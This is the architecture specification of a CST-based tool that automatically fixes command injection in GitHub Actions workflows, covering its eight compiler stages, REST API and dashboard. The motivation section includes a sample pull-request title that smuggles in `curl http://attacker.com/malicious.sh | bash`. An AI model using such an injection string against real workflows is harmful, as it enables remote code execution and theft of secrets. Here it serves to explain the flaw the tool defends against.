# CST Auto-Remediator Architecture and Technical Specification (Version 1.1)

This document serves as the canonical technical specification, compiler reference, and research documentation for the **Concrete Syntax Tree (CST) Auto-Remediator** project. It details the design decisions, system architecture, data flows, security models, verification framework, backend API, frontend dashboard, and roadmap for the project as of **Version 1.1**.

---

## 1. Project Overview

### Research Problem
Continuous Integration and Continuous Deployment (CI/CD) pipelines have become primary targets for supply chain attacks. A particularly severe vulnerability class is **GitHub Actions (GHA) Command Injection**. This occurs when user-controlled, untrusted context data (such as pull request titles, issue comments, branch names, or git commit messages) is evaluated directly inside run scripts without validation or sanitization.

### Motivation: The GitHub Actions Command Injection Threat
In a typical GitHub Actions workflow, steps run commands in a shell environment:
```yaml
- name: Print PR Title
  run: |
    echo "Processing PR: ${{ github.event.pull_request.title }}"
```
If a malicious user submits a pull request with the title `test" && curl http://attacker.com/malicious.sh | bash #`, GitHub Actions evaluates the expression in-line, expanding the run command to:
```bash
echo "Processing PR: test" && curl http://attacker.com/malicious.sh | bash #"
```
This leads to arbitrary remote code execution (RCE) on the runner, exposing secrets, codebases, and credentials.

### Why CST instead of Regular Expressions?
Legacy search-and-replace tools or regular expression (Regex) rewriters are inadequate for securing workflows:
* **Context Blindness**: Regexes cannot distinguish between safe contexts (e.g., single-quoted strings `run: echo '${{ github.event.issue.title }}'` where shells do not evaluate expressions) and unsafe contexts.
* **Format and Layout Corruption**: Regex rewriters modify white space, strip comments, and corrupt custom YAML indentations.
* **Position Ignorance**: Regexes cannot track absolute source character offsets, preventing precise and verifiable file patching.

A **Concrete Syntax Tree (CST)** is a typed, lossless, and character-accurate representation of the source code. It retains 100% of formatting details, including comments, spacing, custom quote styles, and line endings (LF/CRLF), while providing full AST-style traversal and semantic analysis.

### Why Deterministic Remediation?
The remediation engine is strictly deterministic:
* It avoids the unpredictable behavior, latency, and cost of Large Language Models (LLMs).
* It enforces formal compiler transformations: pulling untrusted expression values into step-level environment variables (e.g., `env: ENV_VAR: ${{ ... }}`) and replacing the script expressions with POSIX shell variable references (e.g., `$VAR`).
* Given a specific input workflow, it generates the exact same byte-for-byte output every time, ensuring compilation is reproducible, auditable, and safe.

### Research Objectives
1. **Lossless Remediation**: Secure GHA workflows against command injection automatically.
2. **Format Preservation**: Guarantee that no untouched bytes (including spacing, comments, and empty lines) are modified.
3. **Formal Verification**: Certify every patch with an external verification framework assessing syntax, semantics, format drift, and security completeness.
4. **Production Integration**: Expose the compiler through a REST API backend and an interactive web dashboard for real-time analysis, remediation, and certification.

---

## 2. Compiler Design Philosophy

The architecture of the CST Auto-Remediator is governed by the following core guidelines:

* **Immutable Green CST**: The syntax tree is entirely read-only. Modifying a node returns a new node, leaving original structures untouched. This allows structural sharing and safe multi-pass analysis.
* **Copy-on-Write (CoW)**: When a subtree changes, only nodes on the path from the mutated node up to the tree root are duplicated. All untouched sibling subtrees are structurally shared by reference, minimizing memory allocation.
* **Strict Separation of Concerns**: Compiler stages have exactly one responsibility. Structural parsing, semantic modeling, metadata generation, and security analysis are strictly separated. 
* **Metadata Separation**: CST/Semantic nodes remain pure and syntax-oriented. Metadata facts (such as spans, parent linkages, scope variables, and runner shells) are calculated and cached externally in a `MetadataWrapper` using node object IDs (`id(node)`) as index keys.
* **Post-Serialization Certification**: To guarantee reliability, the verification framework is completely decoupled from the main compiler stages. It treats the serialized output as untrusted and certifies it via five independent read-only verification passes.
* **Stateless API Layer**: The backend API is fully stateless. Each request creates a temporary file, executes the compiler pipeline in-memory, and returns structured results. No server-side state is retained between requests.

---

## 3. System Overview

### High-Level Compilation Pipeline
The compiler translates raw workflow files to safe, certified equivalents through the following pipeline:

```mermaid
graph TD
    A[Original YAML Bytes] --> B[Ingest & Parse - Stage 1]
    B --> C[Concrete Syntax Tree - Stage 2]
    C --> D[Semantic Reconstruction - Stage 3]
    D --> E[Metadata Separation - Stage 4]
    E --> F[Security Taint Analysis - Stage 5]
    F --> G[Mutation Planning - Stage 6]
    G --> H[CST Transformation & Serialization - Stage 7]
    H --> I[Verification & Certification - Stage 8]
    I --> J[Safe Output YAML Bytes]
```

### Full-Stack System Architecture
The compiler is integrated into a production-grade platform with a FastAPI backend and a React web dashboard:

```mermaid
graph LR
    User[User / Browser] --> Frontend[React + Vite Frontend]
    Frontend --> API[FastAPI Backend REST API]
    API --> Compiler[Stage 1-8 Remediator Engine]
    Compiler --> Report[Certification Report & Safe YAML]
    Report --> API
    API --> Frontend
    Frontend --> Display[Dashboard / Analysis / Remediation / Certification UI]
```

### API Request Flow
Every compiler operation follows a stateless request-response pattern:

```mermaid
sequenceDiagram
    participant Client as React Frontend
    participant API as FastAPI Backend
    participant Service as CompilerService
    participant Engine as Compiler Pipeline
    participant Verifier as Stage 8 Verifier

    Client->>API: POST /api/v1/pipeline
    API->>Service: pipeline(PipelineRequest)
    Service->>Engine: remediate_file(tmp_path)
    Engine->>Engine: Stages 1-7
    Engine-->>Service: (yaml, report, context)
    Service->>Verifier: verify_output(context)
    Verifier-->>Service: VerificationReport
    Service-->>API: PipelineResponse
    API-->>Client: JSON Response
```

---

## 4. Compiler Architecture (Detailed Stage Breakdown)

### Stage 1: Ingest & Parse
* **Purpose**: Safe raw ingestion, UTF-8 decoding, and validation of raw workflow bytes into structured, editable collections.
* **Consumes**: Raw file `bytes`.
* **Produces**: `IngestSuccess` (containing a `ruamel.yaml` CommentedMap/Seq, `FileMetadata`, and raw source string) or `IngestFailure` models.
* **Allowed Dependencies**: `pathlib`, `hashlib`, `ruamel.yaml`, `cst_auto_remediator.models`.
* **Forbidden Responsibilities**: Must NOT assess GHA syntax, inspect security, check shells, or perform transformations.
* **Invariants**: 
  * Strict file size limit (Maximum 2 MB).
  * Defensive recursion limits to reject recursive alias-loops (YAML bombs, maximum 10 aliases).
  * Byte-level line-ending detection (dominant LF vs CRLF).
* **Major Classes**: `FileMetadata`, `IngestSuccess`, `IngestFailure`.
* **Major Files**: [ingest.py](file:///c:/CST/src/cst_auto_remediator/ingest.py), [parser.py](file:///c:/CST/src/cst_auto_remediator/yaml_cst/parser.py).

### Stage 2: Concrete Syntax Tree (CST)
* **Purpose**: Reconstruct the lossless, layout-preserving syntax tree from `ruamel.yaml` structures.
* **Consumes**: Parsed `ruamel.yaml` trees and Stage 1 `FileMetadata`.
* **Produces**: A typed, immutable `YamlDocument` CST.
* **Allowed Dependencies**: `uuid`, `dataclasses`, `yaml_cst.nodes`.
* **Forbidden Responsibilities**: Must NOT extract GHA workflow-specific variables, validate security, or evaluate command taints.
* **Invariants**: All nodes (`YamlNode`) must be completely frozen (`frozen=True` dataclasses) and implement value-based structural equality checks (`structurally_equal`).
* **Responsibilities**: Translate maps, sequences, and scalars into immutable CST classes, preserving line/column coordinates.
* **Major Classes**: `YamlNode`, `YamlDocument`, `YamlMapping`, `YamlSequence`, `YamlKeyValue`, `YamlScalar`, `SourceSpan`.
* **Major Files**: [nodes.py](file:///c:/CST/src/cst_auto_remediator/yaml_cst/nodes.py), [builder.py](file:///c:/CST/src/cst_auto_remediator/yaml_cst/builder.py).

### Stage 3: Semantic Reconstruction
* **Purpose**: Parse raw CST structures into a domain-specific GitHub Actions semantic model.
* **Consumes**: `YamlDocument` CST.
* **Produces**: `SemanticBuildResult` containing the structured `Workflow` model and `Diagnostic` warning/error entries.
* **Allowed Dependencies**: `gha_semantic.nodes`, `gha_semantic.scanner`, `yaml_cst.nodes`.
* **Forbidden Responsibilities**: Must NOT resolve shell capabilities, perform data-flow taint analysis, or execute node transformations.
* **Invariants**: Expression scanning must utilize balanced brace matching with brace-nesting awareness.
* **Responsibilities**: Map CST nodes to `Job`, `Step`, `RunCommand`, and `EnvBinding` nodes. Run schema validations (`GHA001`-`GHA010`).
  * **GHA001**: Workflow root must be a mapping.
  * **GHA002**: Missing 'jobs' section in workflow.
  * **GHA003**: Jobs section must be a mapping.
  * **GHA004**: Job '{job_id}' must be a mapping.
  * **GHA005**: Steps in job '{job_id}' must be a sequence.
  * **GHA006**: Step at index {step_idx} in job '{job_id}' must be a mapping.
  * **GHA007**: Id in step {step_idx} of job '{job_id}' must be a scalar.
  * **GHA008**: Run command in step {step_idx} of job '{job_id}' must be a scalar.
  * **GHA009**: Env block in step {step_idx} of job '{job_id}' must be a mapping.
  * **GHA010**: Env binding in step {step_idx} of job '{job_id}' must have a scalar key and value.
* **Major Classes**: `Workflow`, `Job`, `Step`, `RunCommand`, `EnvBinding`, `ExpressionSite`, `Diagnostic`.
* **Major Files**: [nodes.py](file:///c:/CST/src/cst_auto_remediator/gha_semantic/nodes.py), [scanner.py](file:///c:/CST/src/cst_auto_remediator/gha_semantic/scanner.py), [builder.py](file:///c:/CST/src/cst_auto_remediator/gha_semantic/builder.py).

### Stage 4: Metadata Separation
* **Purpose**: Accumulate positions, environment scopes, and runner shell properties without dirtying CST/Semantic nodes.
* **Consumes**: `Workflow` semantic hierarchy.
* **Produces**: `MetadataWrapper` instance containing cached, resolved metadata providers.
* **Allowed Dependencies**: `gha_metadata.nodes`, `gha_metadata.providers`, `gha_semantic.nodes`.
* **Forbidden Responsibilities**: Must NOT classify security taints (e.g. no "safe/untrusted" labeling) or perform script alterations.
* **Invariants**: Total separation of concerns; metadata objects are mapped to semantic node Python object IDs (`id(node)`) inside the central lookup registry.
* **Responsibilities**: Determine scope-inherited environment tables, evaluate job-level runs-on attributes to determine runner defaults, determine step-declared shells and shell capabilities, and resolve expression stable paths.
* **Major Classes**: `MetadataWrapper`, `MetadataProvider`, `PositionProvider`, `ScopeProvider`, `ShellProvider`, `ExpressionProvider`.
* **Major Files**: [engine.py](file:///c:/CST/src/cst_auto_remediator/gha_metadata/engine.py), [nodes.py](file:///c:/CST/src/cst_auto_remediator/gha_metadata/nodes.py), [providers.py](file:///c:/CST/src/cst_auto_remediator/gha_metadata/providers.py).

### Stage 5: Security Analysis
* **Purpose**: Implement expression risk classification, sink checking, and runner validation rules.
* **Consumes**: `Workflow` model and Stage 4 `MetadataWrapper`.
* **Produces**: `SecurityAnalysisResult` containing classifications and compiler security warnings.
* **Allowed Dependencies**: `gha_analysis.nodes`, `gha_analysis.classifier`, `gha_analysis.validator`, `gha_analysis.diagnostics`.
* **Forbidden Responsibilities**: Must NOT generate variable names, plan mutations, or modify the CST.
* **Invariants**: Analysis decisions must be deterministic. Environment variable taint propagation must recursively resolve nested expressions.
* **Responsibilities**: Analyze context paths (e.g., `github.event.issue.title` as `UNTRUSTED`), check shell/runner support, detect shell quoting states, and check script command sinks (`eval`, command substitution).
  * **ANA001**: Unknown expression source context (Warning).
  * **ANA002**: Unsupported step shell environment (Error).
  * **ANA003**: Unsupported block scalar format (Warning).
  * **ANA004**: Unsafe expression reaches shell command execution sink (Error).
  * **ANA005**: Safe expression (Warning/Info).
* **Major Classes**: `SecurityAnalysisResult`, `ExpressionClassification`, `AnalysisStatistics`.
* **Major Files**: [analyzer.py](file:///c:/CST/src/cst_auto_remediator/gha_analysis/analyzer.py), [classifier.py](file:///c:/CST/src/cst_auto_remediator/gha_analysis/classifier.py), [validator.py](file:///c:/CST/src/cst_auto_remediator/gha_analysis/validator.py), [nodes.py](file:///c:/CST/src/cst_auto_remediator/gha_analysis/nodes.py), [diagnostics.py](file:///c:/CST/src/cst_auto_remediator/gha_analysis/diagnostics.py).

### Stage 6: Mutation Planning
* **Purpose**: Build a plan of mutations for vulnerable steps.
* **Consumes**: `SecurityAnalysisResult` and Stage 4 `MetadataWrapper`.
* **Produces**: `MutationPlan`.
* **Allowed Dependencies**: `gha_transform.nodes`, `gha_transform.namer`.
* **Forbidden Responsibilities**: Must NOT execute changes on CST nodes or serialize code.
* **Invariants**: POSIX-compliant variable names must be collision-free across workflow, job, and step scopes. If an expression is already bound to an env variable in the step scope, reuse it.
* **Responsibilities**: Generate unique uppercase SCREAMING_SNAKE env variable names, append suffix hashes when naming collisions occur, and map replacement string slices.
* **Major Classes**: `MutationPlanner`, `MutationPlan`, `StepMutation`, `SiteReplacement`, `EnvVarEntry`.
* **Major Files**: [planner.py](file:///c:/CST/src/cst_auto_remediator/gha_transform/planner.py), [namer.py](file:///c:/CST/src/cst_auto_remediator/gha_transform/namer.py), [nodes.py](file:///c:/CST/src/cst_auto_remediator/gha_transform/nodes.py).

### Stage 7: Format-Preserving Transformation
* **Purpose**: Apply planned changes to the Green CST using Copy-on-Write techniques and generate the final output bytes.
* **Consumes**: `MutationPlan`, original `ruamel.yaml` root, and original CST `YamlDocument`.
* **Produces**: Mutated CST `YamlDocument`, serialized YAML `bytes`, and `TransformationResult`.
* **Allowed Dependencies**: `gha_transform.transformer`, `gha_transform.serializer`, `gha_transform.rtl`, `yaml_cst.nodes`.
* **Forbidden Responsibilities**: Must NOT recalculate security taint, run validation checks, or touch the file system.
* **Invariants**: Unchanged sibling subtrees must retain python object identity (Structural Sharing). Spacing, layout, and line endings must be preserved.
* **Responsibilities**: Rebuild step mapping nodes to inject `env` keys and update script values, perform right-to-left (RTL) run replacements to prevent offset drifting, synchronize CST mutations back to a `ruamel.yaml` copy, restore blank lines, and output UTF-8 bytes.
* **Stage 6 Boundary Note**: The `CSTTransformer` class owns mutation only. It does not rebuild or re-parse the semantic model — `TransformationResult.workflow` is always `None` after this stage. Callers must call `build_semantic_model(result.cst)` themselves if they need the post-transform semantic view.
* **Major Classes**: `CSTTransformer`, `SerializationContext`, `TransformationResult`.
* **Major Files**: [transformer.py](file:///c:/CST/src/cst_auto_remediator/gha_transform/transformer.py), [serializer.py](file:///c:/CST/src/cst_auto_remediator/gha_transform/serializer.py), [rtl.py](file:///c:/CST/src/cst_auto_remediator/gha_transform/rtl.py).

### Stage 8: Verification & Certification
* **Purpose**: Inspect the generated output bytes and verify compliance with compiler invariants and security contracts.
* **Consumes**: `VerificationContext` (original and output strings, CSTs, semantic models, and ruamel documents).
* **Produces**: `VerificationReport` containing certification findings, invariant results, and statistics.
* **Allowed Dependencies**: `gha_verify.verify`, `gha_verify.report`, `gha_verify.utils`, `gha_verify.passes.*`.
* **Forbidden Responsibilities**: Must NOT modify the YAML output, write files, or interact with compiler mutation stages. It is strictly read-only.
* **Invariants**: Verification must be treated as an independent certification layer outside the compiler pipeline.
* **Responsibilities**: Run five verification passes (Syntax, Semantic, Format, Security, Invariant), flag diagnostic codes (`VER001`-`VER012`), and evaluate invariants (`INV-IDEM`, `INV-DET`, etc.).
* **Shared Utilities**: The `gha_verify.utils` module provides common helpers used across all verification passes: `to_primitive()` for recursive CST-to-Python-primitive normalization, `find_entry_value()` for key lookup in `YamlMapping` nodes, `get_mutated_step_indices()` for detecting which steps were actually modified, and `compare_property()` for structured semantic comparison with diagnostic generation.
* **Major Classes**: `SyntaxPass`, `SemanticPass`, `FormatPass`, `SecurityPass`, `InvariantPass`, `VerificationReport`, `VerificationContext`, `VerificationFinding`, `InvariantResult`.
* **Major Files**: [verify.py](file:///c:/CST/src/cst_auto_remediator/gha_verify/verify.py), [report.py](file:///c:/CST/src/cst_auto_remediator/gha_verify/report.py), [utils.py](file:///c:/CST/src/cst_auto_remediator/gha_verify/utils.py), [passes/](file:///c:/CST/src/cst_auto_remediator/gha_verify/passes).

---

## 5. Compiler Principles

The correctness of the CST Auto-Remediator relies on eight core compiler design principles:

| Principle | Description | Justification |
| :--- | :--- | :--- |
| **Immutable Green CST** | All syntax nodes are read-only. Modifications return new instances. | Prevents side-effects during multi-pass analyses and enables clean backtracking. |
| **Copy-on-Write (CoW)** | Mutating a node duplicates its ancestors up to the root, leaving others unchanged. | Optimizes memory usage by minimizing copying to modified paths. |
| **Structural Sharing** | Untouched subtrees are shared by reference between original and mutated trees. | Drastically reduces allocation costs and preserves node references. |
| **Metadata Separation** | Spans, scopes, and shells are cached in a wrapper indexed by node object ID (`id(node)`). | Keeps CST and semantic node classes pure, syntax-focused, and free of analysis state. |
| **Semantic Reconstruction** | Walks the raw CST to build a model representing GHA steps and runs. | Decouples structural syntax details from domain-specific GitHub Actions workflow logic. |
| **Deterministic Analysis** | Replaces statistical/LLM heuristics with exact, scope-based semantic rules. | Ensures builds are reproducible, predictable, and verifiable in safety-critical pipelines. |
| **Format Preservation** | Detects spacing, restores blank lines, and preserves quote styles. | Ensures diff output contains only security changes, with no formatting drift. |
| **Verification Framework** | Re-parses and checks the output document through an external test harness. | Certifies compilation correctness and protects against silent compiler regressions. |

---

## 6. Compiler Guarantees (Version 1.1)

The Version 1.1 compiler guarantees the following behaviors to downstream systems:

* **Deterministic Output**: For any given input, the compiler will generate the exact same byte-for-byte output, regardless of execution environment.
* **Immutable CST**: CST structures are guaranteed to remain side-effect free.
* **No Regex Rewriting**: Every syntax check and modification utilizes structured tree operations, guaranteeing that context boundaries are respected.
* **No Raw YAML Patching**: Layout is updated through formal serialization synchronization rather than unstructured string inserts.
* **Formatting Preservation**: Indentation, comments, and empty lines are preserved exactly across all unmodified steps.
* **Idempotent Remediation**: Running the remediator on a previously remediated workflow will yield a byte-identical output, preventing redundant modifications.
* **Structural Verification**: Re-parsing is verified to prevent syntax errors.
* **Semantic Verification**: Guarantees that global, job, and step settings remain isomorphic (unchanged).
* **Security Verification**: Confirms that no untrusted expressions remain in the run commands of patched steps and that no prior bailout rules were silently bypassed.
* **Stateless API Execution**: Every API request is self-contained. No server-side state persists between requests.

---

## 7. Repository Structure and Dependency Flow

### Repository Organization

```
CST/
├── src/                              # Source directory
│   └── cst_auto_remediator/          # Core compiler package root
│       ├── yaml_cst/                 # [Core] Stage 1 & 2: parser, builder, and nodes
│       ├── gha_semantic/             # [Core] Stage 3: semantic model nodes, builder, and scanner
│       ├── gha_metadata/             # [Core] Stage 4: metadata engine and position/scope/shell providers
│       ├── gha_analysis/             # [Core] Stage 5: security analyzer, classifiers, and validators
│       ├── gha_transform/            # [Core] Stage 6 & 7: planners, transformers, and serializers
│       ├── gha_verify/               # [Core] Stage 8: verification orchestrator, passes, and utils
│       ├── models.py                 # [Core] Shared compiler data types and ReasonCodes
│       ├── pipeline.py               # [Core] Main pipeline orchestrator (Stages 1-7 coordination)
│       ├── ingest.py                 # [Core] Stage 1 entry point
│       ├── mutate.py                 # [Deprecated] Legacy CST-aware mutation (deprecated, preserved for compatibility)
│       ├── traverse.py               # [Deprecated] Legacy traversal logic (deprecated)
│       ├── classify.py               # [Deprecated] Legacy classification helper (deprecated)
│       └── validate.py               # [Deprecated] Legacy validation checks (deprecated)
├── backend/                          # [Production] FastAPI REST API backend
│   ├── app/
│   │   ├── main.py                   # FastAPI application entry point
│   │   ├── api/                      # API routing and dependency injection
│   │   │   ├── router.py             # Central API router mounting all route modules
│   │   │   ├── dependencies.py       # Dependency injection for CompilerService
│   │   │   └── routes/               # Individual route handlers
│   │   │       ├── health.py         # GET /health — System health check
│   │   │       ├── version.py        # GET /version — Compiler and API version info
│   │   │       ├── analyze.py        # POST /analyze — Security analysis only
│   │   │       ├── remediate.py      # POST /remediate — Full remediation with diff
│   │   │       ├── verify.py         # POST /verify — Verification of original vs remediated
│   │   │       └── pipeline.py       # POST /pipeline — Full Stage 1-8 pipeline execution
│   │   ├── compiler/                 # Compiler integration layer
│   │   │   ├── service.py            # Abstract CompilerService interface
│   │   │   ├── adapter.py            # RealCompilerService concrete implementation
│   │   │   └── mapper.py             # Report-to-API schema mapping utilities
│   │   ├── schemas/                  # Pydantic request/response schemas
│   │   │   ├── common.py             # CamelCaseModel base class
│   │   │   ├── health.py             # HealthResponse, VersionResponse
│   │   │   ├── analyze.py            # AnalyzeRequest, AnalyzeResponse, DiagnosticEntry, AnalyzeMetrics
│   │   │   ├── remediate.py          # RemediateRequest, RemediateResponse, RemediateContext
│   │   │   ├── verify.py             # VerifyRequest, VerifyResponse, VerificationFinding, InvariantResult
│   │   │   └── pipeline.py           # PipelineRequest, PipelineResponse, StageExecution, CompilerDecision
│   │   ├── core/                     # Cross-cutting infrastructure
│   │   │   ├── config.py             # Application settings (CORS, version, file size limits)
│   │   │   ├── exceptions.py         # CSTAPIException, global exception handlers
│   │   │   ├── middleware.py         # RequestIdMiddleware, ExecutionTimingMiddleware
│   │   │   └── logging.py            # Structured logging utilities
│   │   └── utils/                    # Request parsing utilities
│   │       └── parser.py             # Multi-format payload parsers (JSON + multipart)
│   ├── tests/                        # Backend API test suite
│   ├── requirements.txt              # Backend Python dependencies
│   ├── backend_architecture.md       # Backend architecture documentation
│   └── openapi_schema.json           # Generated OpenAPI specification
├── frontend/                         # [Production] React + Vite web dashboard
│   ├── src/
│   │   ├── App.tsx                   # Root application component
│   │   ├── main.tsx                  # Vite entry point
│   │   ├── index.css                 # Global styles
│   │   ├── pages/                    # Page-level components
│   │   │   ├── Dashboard.tsx         # Overview dashboard with system metrics
│   │   │   ├── Analyze.tsx           # Interactive security analysis page
│   │   │   ├── Remediate.tsx         # Workflow remediation with diff view
│   │   │   ├── Pipeline.tsx          # Full Stage 1-8 pipeline visualization
│   │   │   ├── Certification.tsx     # Verification and certification results
│   │   │   ├── Reports.tsx           # Historical analysis reports
│   │   │   ├── Docs.tsx              # Documentation viewer
│   │   │   └── Settings.tsx          # Application settings
│   │   ├── components/               # Reusable UI components
│   │   │   ├── ErrorBoundary.tsx     # React error boundary
│   │   │   ├── layout/              # Layout components (sidebar, header, etc.)
│   │   │   └── ui/                   # Shared UI primitives
│   │   ├── routes/                   # Client-side routing
│   │   │   ├── router.tsx            # React Router configuration with lazy loading
│   │   │   └── ProtectedRoute.tsx    # Route guards
│   │   ├── services/                 # API client services
│   │   ├── hooks/                    # Custom React hooks
│   │   ├── store/                    # Zustand state management
│   │   ├── providers/                # Context providers (Query, Theme, Router)
│   │   ├── types/                    # TypeScript type definitions
│   │   ├── config/                   # Frontend configuration
│   │   ├── lib/                      # Utility libraries
│   │   └── mocks/                    # Mock data for development
│   ├── package.json                  # Frontend dependencies
│   ├── vite.config.ts                # Vite build configuration
│   ├── tailwind.config.js            # TailwindCSS theme configuration
│   └── tsconfig.json                 # TypeScript configuration
├── tests/                            # [Support] Comprehensive compiler test suite
├── testing/                          # [Support] Complex integration test cases and scripts
├── scripts/                          # [Support] Maintenance and code regeneration scripts
├── fixtures/                         # [Support] Static test workflow files (.yml) and expected schemas
├── docs/                             # [Support] Additional documentation
├── edge_cases/                       # [Support] Edge case test workflows
├── Research/                         # [Support] Research papers and references
├── pyproject.toml                    # Project metadata and dependency configuration
└── explanation.md                    # Project architectural specification (this document)
```

### Package Dependency Flow

To maintain strict modularity, compiler packages are organized in a unidirectional dependency graph. No reverse dependencies or circular imports are permitted:

```mermaid
graph TD
    yaml_cst --> gha_semantic
    gha_semantic --> gha_metadata
    gha_metadata --> gha_analysis
    gha_analysis --> gha_transform
    gha_transform --> gha_verify
```

Each package is restricted to importing only from packages positioned above it in the graph. This guarantees that compilation concerns remain isolated.

### Backend Dependency Flow

The backend follows a layered architecture with strict unidirectional imports:

```mermaid
graph TD
    Routes[API Routes] --> Schemas[Pydantic Schemas]
    Routes --> Dependencies[Dependency Injection]
    Dependencies --> Service[CompilerService Interface]
    Service --> Adapter[RealCompilerService]
    Adapter --> Mapper[Report Mapper]
    Adapter --> Compiler[Core Compiler Pipeline]
    Routes --> Utils[Request Parser Utils]
    Middleware[Middleware Layer] --> Logging[Structured Logging]
    Middleware --> Config[Settings / Config]
```

---

## 8. Data Flow Model

The compiler processes data by transitioning through the following Python objects:

```
  [Bytes] Raw YAML input bytes
     |
     v (Stage 1: ingest.py / parser.py)
  [ParsedDocument] ruamel.yaml CommentedMap / CommentedSeq
     |
     v (Stage 2: builder.py)
  [YamlDocument] Lossless CST representation
     |
     v (Stage 3: gha_semantic/builder.py)
  [Workflow] Domain semantic model
     |
     v (Stage 4: gha_metadata/engine.py)
  [MetadataWrapper] Position, scope, shell, and duplicate provider cache
     |
     v (Stage 5: gha_analysis/analyzer.py)
  [SecurityAnalysisResult] Taint classifications, decisions, and diagnostics
     |
     v (Stage 6: gha_transform/planner.py)
  [MutationPlan] Naming calculations, env entries, and replacement offsets
     |
     v (Stage 7: gha_transform/transformer.py)
  [TransformationResult] Mutated YamlDocument (generated via Copy-on-Write)
     |
     v (Stage 7: gha_transform/serializer.py)
  [Bytes] Formatted, comment-preserved output YAML bytes
     |
     v (Stage 8: gha_verify/verify.py)
  [VerificationReport] Pass/Fail decision, findings list, and invariant results
```

---

## 9. Backend API Architecture

### Overview

The backend is a production-grade FastAPI application that wraps the core compiler pipeline in a stateless REST API. It is located in the [backend/](file:///c:/CST/backend) directory.

### Application Entry Point

The FastAPI application is defined in [main.py](file:///c:/CST/backend/app/main.py) and configures:
* **Lifespan Management**: Records startup timestamp for uptime tracking.
* **CORS Middleware**: Allows cross-origin requests from the frontend dev server (`localhost:5173`, `localhost:3000`).
* **GZip Middleware**: Compresses responses larger than 1000 bytes.
* **Request ID Middleware**: Injects unique `X-Request-ID` headers for request tracing.
* **Execution Timing Middleware**: Measures and returns request processing time via `X-Process-Time` headers.
* **Exception Handlers**: Registers structured error responses for `CSTAPIException`, `RequestValidationError`, and unhandled exceptions.

### API Endpoints

All endpoints are mounted under the `/api/v1` prefix.

| Method | Path | Description | Request Schema | Response Schema |
| :--- | :--- | :--- | :--- | :--- |
| `GET` | `/api/v1/health` | System health check with uptime and version info | — | `HealthResponse` |
| `GET` | `/api/v1/version` | Compiler and API version information | — | `VersionResponse` |
| `POST` | `/api/v1/analyze` | Analyze workflow YAML for security vulnerabilities | `AnalyzeRequest` | `AnalyzeResponse` |
| `POST` | `/api/v1/remediate` | Remediate workflow with diff summary and download | `RemediateRequest` | `RemediateResponse` |
| `POST` | `/api/v1/verify` | Verify original vs remediated YAML correctness | `VerifyRequest` | `VerifyResponse` |
| `POST` | `/api/v1/pipeline` | Execute full Stages 1-8 pipeline with stage-by-stage reporting | `PipelineRequest` | `PipelineResponse` |

### Service Architecture

The backend uses an **Abstract Service / Concrete Adapter** pattern to decouple API routing from compiler logic:

* **`CompilerService`** ([service.py](file:///c:/CST/backend/app/compiler/service.py)): Abstract base class defining four operations: `analyze()`, `remediate()`, `verify()`, and `pipeline()`.
* **`RealCompilerService`** ([adapter.py](file:///c:/CST/backend/app/compiler/adapter.py)): Concrete implementation that:
  * Creates temporary files for stateless compiler execution.
  * Invokes `remediate_file()` with `return_context=True` to capture the `VerificationContext`.
  * Maps raw compiler report entries to API-compatible `DiagnosticEntry` schemas via the [mapper.py](file:///c:/CST/backend/app/compiler/mapper.py) module.
  * For the `/verify` endpoint, optimizes structural sharing by checking if the user's remediated YAML matches the compiler's output, preserving CoW/node reference invariant checks.
  * For the `/pipeline` endpoint, executes `remediate_file()` once and then runs `verify_output()` separately, reporting per-stage timing and status.

### Request Parsing

The [parser.py](file:///c:/CST/backend/app/utils/parser.py) module supports dual input modes for all compiler endpoints:
* **JSON Body**: Standard `application/json` payloads with `file_content` and `file_name` fields.
* **Multipart Upload**: `multipart/form-data` file uploads for direct `.yml` file submission.

### Error Handling

The [exceptions.py](file:///c:/CST/backend/app/core/exceptions.py) module defines:
* **`CSTAPIException`**: Custom exception with structured `status_code`, `message`, `code`, and `details` fields. Used for compiler-level errors (`EMPTY_PAYLOAD`, `FILE_TOO_LARGE`, `INVALID_ENCODING`, `COMPILER_PIPELINE_ERROR`, `COMPILER_VERIFICATION_FAILURE`, `PARSER_FAILURE`, `VERIFIER_ERROR`).
* **`RequestValidationError` handler**: Transforms Pydantic validation errors into structured JSON responses with code `VALIDATION_ERROR`.
* **Unhandled exception handler**: Catches all unhandled exceptions and returns generic error responses with code `INTERNAL_SERVER_ERROR`.

### Pipeline Response Structure

The `/pipeline` endpoint returns a comprehensive `PipelineResponse` containing:
* **`stages`**: An ordered list of `StageExecution` objects (stages 1-8), each with `stage`, `name`, `status` (COMPLETED/SKIPPED/BLOCKED/FAILED), `duration_ms`, `reason`, and `logs`.
* **`decision`**: A `CompilerDecision` object with `syntaxState`, `analysisState`, `transformationState`, `verificationState`, and `reason`.
* **`metrics`**: A `PipelineMetrics` object with `linesParsed`, `stepsFound`, `expressionsFound`, `untrustedFound`, `mutationsPlanned`, `compilationTimeMs`, and `verificationTimeMs`.

---

## 10. Frontend Dashboard Architecture

### Overview

The frontend is a React single-page application (SPA) built with Vite, TypeScript, and TailwindCSS. It is located in the [frontend/](file:///c:/CST/frontend) directory.

### Technology Stack

| Technology | Version | Purpose |
| :--- | :--- | :--- |
| React | 19.x | UI component library |
| Vite | 8.x | Build tool and dev server |
| TypeScript | 6.x | Type-safe JavaScript |
| TailwindCSS | 4.x | Utility-first CSS framework |
| React Router | 6.x | Client-side routing with lazy loading |
| TanStack React Query | 5.x | Server state management and caching |
| Zustand | 5.x | Lightweight client-side state management |
| Axios | 1.x | HTTP client for API communication |
| Lucide React | 1.x | Icon library |
| React Hook Form + Zod | 7.x + 4.x | Form management and validation |

### Application Structure

The application is structured around a provider hierarchy:

```mermaid
graph TD
    ErrorBoundary --> QueryProvider
    QueryProvider --> ThemeProvider
    ThemeProvider --> RouterProvider
    RouterProvider --> Layout
    Layout --> Pages[Page Components]
```

### Pages

| Page | Route | Purpose |
| :--- | :--- | :--- |
| **Dashboard** | `/` | Overview dashboard with system metrics and quick actions |
| **Analyze** | `/analyze` | Interactive security analysis with inline expression highlighting |
| **Remediate** | `/remediate` | Full remediation workflow with unified diff view and YAML download |
| **Pipeline** | `/pipeline` | Stage-by-stage pipeline visualization with real-time status tracking |
| **Certification** | `/certification` | Verification and certification result display with invariant details |
| **Reports** | `/reports` | Historical analysis report listing and review |
| **Docs** | `/docs` | Embedded documentation viewer |
| **Settings** | `/settings` | Application configuration and preferences |

### Key Design Patterns

* **Lazy Loading**: All page components are loaded lazily via `React.lazy()` with a shared loading spinner fallback. This optimizes initial bundle size and provides a smooth loading experience.
